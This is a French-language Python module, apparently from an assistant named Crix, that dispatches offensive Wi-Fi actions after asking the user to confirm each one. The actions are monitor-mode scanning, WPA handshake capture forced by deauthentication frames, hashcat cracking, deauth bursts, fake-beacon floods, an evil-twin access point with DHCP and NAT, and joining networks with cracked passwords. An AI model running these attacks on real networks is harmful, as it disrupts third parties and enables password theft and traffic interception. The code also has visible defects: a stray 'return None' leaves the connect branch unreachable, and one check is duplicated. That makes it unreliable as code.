"""
Exécution : chaque intention active devient une réponse française et, quand c'est long, une
tâche de fond — exactement le contrat des autres modules de Crix.

Deux règles non négociables, héritées du cahier des charges :
  - tout ce qui change l'état du réseau passe par ctx.confirmer() ;
  - tout ce qui peut durer (scan, capture, cassage, flood) part en arrière-plan pour que
    Crix reste utilisable pendant ce temps.
"""

import actions
from . import analyse as moteur
from . import audit, capture, cassage, emission, plateforme, rapport, scan , branchement

def bssid_du_pcap(fichier):
    return fichier.stem[:12].lower() if len(fichier.stem) >= 12 else fichier.stem

def _lancer_ou_executer(ctx, titre, travail, message):
    if ctx.tache is not None:
        ctx.tache(titre, travail)
        return message, True
    return travail(ctx)


def _iface(intention):
    return intention.get("iface") or plateforme.interface_par_defaut()


def executer(intention, ctx):
    genre = intention["type"]

    if genre == "wifi_actif_etat":
        return plateforme.diagnostic(), False

    if genre == "wifi_actif_arreter":
        return ("Les actions radio lancées depuis Crix s'arrêtent à la fin de leur étape en cours. "
                "Pour un jumeau qui tourne encore, ferme sa fenêtre ou dis « arrête le jumeau »."), False

    if genre == "wifi_actif_scan":
        manque = plateforme.pret(moniteur=True)
        if manque:
            return manque, False
        duree = intention.get("duree", 45)
        if not ctx.confirmer("Je passe la carte Wi-Fi en mode moniteur pendant " + str(duree) + " secondes pour écouter "
                             "les réseaux autour. Aucune trame n'est émise, mais ta connexion est coupée pendant l'écoute. D'accord ?"):
            return "D'accord, je n'écoute pas.", False

        def travail(c):
            c.etat("reflexion")
            try:
                iface = _iface(intention)
                aps = scan.scan_avec_saut(iface, duree)
                if not aps:
                    return "Je n'ai capté aucun réseau (trop loin, ou carte peu sensible).", False
                scan.enregistrer(aps)
                analyses = [(ap, moteur.analyser([ap])) for ap in aps]
                return ("J'ai capté " + str(len(aps)) + " réseaux :\n" + rapport.inventaire_texte(aps)
                        + "\n\nAnalyse :\n" + rapport.global_texte(analyses[:6])), True
            except actions.ActionErreur as erreur:
                return str(erreur), False

        return _lancer_ou_executer(ctx, "Scan Wi-Fi actif", travail,
                                   "C'est parti : j'écoute les réseaux pendant " + str(duree) + " s en arrière-plan.")

    if genre == "wifi_actif_audit":
        manque = plateforme.pret(moniteur=True)
        if manque:
            return manque, False
        duree = intention.get("duree", 45)
        if not ctx.confirmer("Je fais un audit actif complet : écoute des réseaux autour pendant " + str(duree)
                             + " secondes, analyse, puis rapport écrit dans mon espace de travail. D'accord ?"):
            return "D'accord, je n'audite pas.", False

        def travail(c):
            c.etat("reflexion")
            try:
                return audit.audit(_iface(intention), duree)
            except actions.ActionErreur as erreur:
                return str(erreur), False

        return _lancer_ou_executer(ctx, "Audit Wi-Fi actif", travail,
                                   "C'est parti : audit actif en arrière-plan, le rapport suivra.")

    if genre == "wifi_actif_capture":
        manque = plateforme.pret(moniteur=True, emission=True)
        if manque:
            return manque, False
        bssid = intention.get("bssid")
        if not bssid:
            return ("Il me faut l'adresse du point d'accès (BSSID). Dis « scanne les réseaux autour » "
                    "puis donne-la moi, par exemple : capture le handshake de aa:bb:cc:dd:ee:ff."), False
        if not ctx.confirmer("Je capture le handshake de " + bssid + ". J'éteins ta connexion pendant la capture "
                             "et j'envoie quelques trames de déconnexion pour forcer un client à se réauthentifier. D'accord ?"):
            return "D'accord, je ne capture pas.", False

        def travail(c):
            c.etat("reflexion")
            try:
                etat = capture.capturer_complet(_iface(intention), bssid,
                                                client=intention.get("client"),
                                                delai=intention.get("duree", 90))
            except actions.ActionErreur as erreur:
                return str(erreur), False
            if not etat["valide"]:
                return ("Capture terminée mais handshake incomplet (M1=" + str(bool(etat["m1"]))
                        + ", M2=" + str(bool(etat["m2"])) + "). Réessaie plus près, ou avec un client actif."), False
            texte = "Handshake capturé : " + etat["pcap"]
            if etat["pmkid"]:
                texte += "\nPMKID relevé en prime : " + etat["pmkid"]
            texte += "\nDis « casse " + etat["pcap"] + " » pour tenter le mot de passe."
            return texte, True

        return _lancer_ou_executer(ctx, "Capture de handshake", travail,
                                   "C'est parti : capture en arrière-plan, ça peut prendre une minute et demie.")

    if genre == "wifi_actif_casser":
        manque = plateforme.pret(cassage=True)
        if manque:
            return manque, False
        fichier = intention.get("fichier")
        if not fichier:
            recents = sorted(plateforme.dossier_audits().glob("*.pcap"), key=lambda p: p.stat().st_mtime, reverse=True)
            if not recents:
                return "Aucune capture à casser : lance d'abord une capture de handshake.", False
            fichier = recents[0].name
        chemin = plateforme.dossier_audits() / fichier
        if not chemin.is_file():
            return "Je ne trouve pas « " + fichier + " » dans mon dossier d'audits.", False
        cible = chemin if chemin.suffix == ".hc22000" else chemin
        if not ctx.confirmer("Je lance hashcat sur « " + fichier + " » (dictionnaire ou masque). C'est du calcul pur, "
                             "hors ligne : ça peut durer longtemps et chauffer. D'accord ?"):
            return "D'accord, je ne casse pas.", False

        def travail(c):
            c.etat("reflexion")
            try:
                hash_ = cible if cible.suffix == ".hc22000" else cassage.convertir(cible)
                resultat = cassage.casser(hash_, dictionnaire=intention.get("dictionnaire"),
                                          masque=intention.get("masque"))
            except actions.ActionErreur as erreur:
                return str(erreur), False
            mot = cassage.trouve(hash_)
            if mot:
                branchement.retenir(bssid_du_pcap(hash_), mot)
                return ("Mot de passe trouvé : " + mot
                        + "\nDis « connecte-toi avec le mot de passe trouvé » pour que je m'y connecte."), True
            if mot:
                return "Mot de passe trouvé : " + mot, True
            return "Rien trouvé avec cette tentative.\nCommande : " + resultat["commande"], False

        return _lancer_ou_executer(ctx, "Cassage Wi-Fi", travail,
                                   "C'est parti : cassage en arrière-plan. Tu peux continuer à me parler.")

    if genre == "wifi_actif_deauth":
        manque = plateforme.pret(moniteur=True, emission=True)
        if manque:
            return manque, False
        bssid = intention.get("bssid")
        if not bssid:
            return "Quel réseau viser ? Donne le BSSID (visible dans un scan).", False
        if not ctx.confirmer("J'envoie une rafale de déconnexions sur " + bssid + " : tous ses clients seront éjectés "
                             "et se reconnecteront seuls. D'accord ?"):
            return "D'accord, pas de déauth.", False
        try:
            carte = plateforme.radio(_iface(intention))
            carte.mode_moniteur()
            envoyees = emission.deauth_en_rafale(carte.interface_scapy(), bssid, tours=intention.get("tours", 20))
            carte.mode_normal()
        except actions.ActionErreur as erreur:
            return str(erreur), False
        return "Déauth terminée : " + str(envoyees) + " trames envoyées sur " + bssid + ".", True

    if genre == "wifi_actif_beacon":
        manque = plateforme.pret(moniteur=True, emission=True)
        if manque:
            return manque, False
        duree = intention.get("duree", 30)
        if not ctx.confirmer("J'inonde le voisinage de faux réseaux pendant " + str(duree) + " secondes. D'accord ?"):
            return "D'accord, pas de flood.", False
        try:
            carte = plateforme.radio(_iface(intention))
            carte.mode_moniteur()
            emises = emission.flood_balises(carte.interface_scapy(), duree)
            carte.mode_normal()
        except actions.ActionErreur as erreur:
            return str(erreur), False
        return "Flood terminé : " + str(emises) + " fausses balises émises.", True

    if genre == "wifi_actif_jumeau":
        manque = plateforme.pret(moniteur=True, jumeau=True)
        if manque:
            return manque, False
        if not intention.get("ssid"):
            return "Quel nom de réseau imiter ? Dis par exemple : « monte un jumeau sur MaBox » (puis « arrête le jumeau »).", False
        amont = plateforme.interface_amont()
        if not ctx.confirmer("Je monte un point d'accès jumeau nommé « " + intention["ssid"] + " » sur le canal "
                             + str(intention["canal"]) + ", avec DHCP et NAT vers " + str(amont or "internet")
                             + ". Les clients qui s'y connectent passeront par ce PC. D'accord ?"):
            return "D'accord, pas de jumeau.", False
        try:
            processus, dossier = emission.jumeau(_iface(intention), intention["ssid"], intention["canal"], amont)
        except actions.ActionErreur as erreur:
            return str(erreur), False
        return ("Jumeau « " + intention["ssid"] + " » actif (PID " + str(processus.pid) + "), configs dans "
                + dossier.name + ". Les clients obtiendront une adresse en 10.66.0.x."), True

    return None
    if genre == "wifi_actif_connecter":
        info = branchement.dernier()
        if not info:
            return "Je n'ai encore cassé aucun réseau. Lance une capture puis « casse le handshake ».", False
        ssid = intention.get("ssid") or info["ssid"]
        if not ctx.confirmer("Je crée un profil Windows pour « " + ssid + " » avec le mot de passe trouvé ("
                             + info["mot_de_passe"] + ") et je m'y connecte. D'accord ?"):
            return "D'accord, je ne touche pas au réseau.", False
        try:
            return branchement.connecter(ssid, info["mot_de_passe"]), True
        except actions.ActionErreur as erreur:
            return str(erreur), False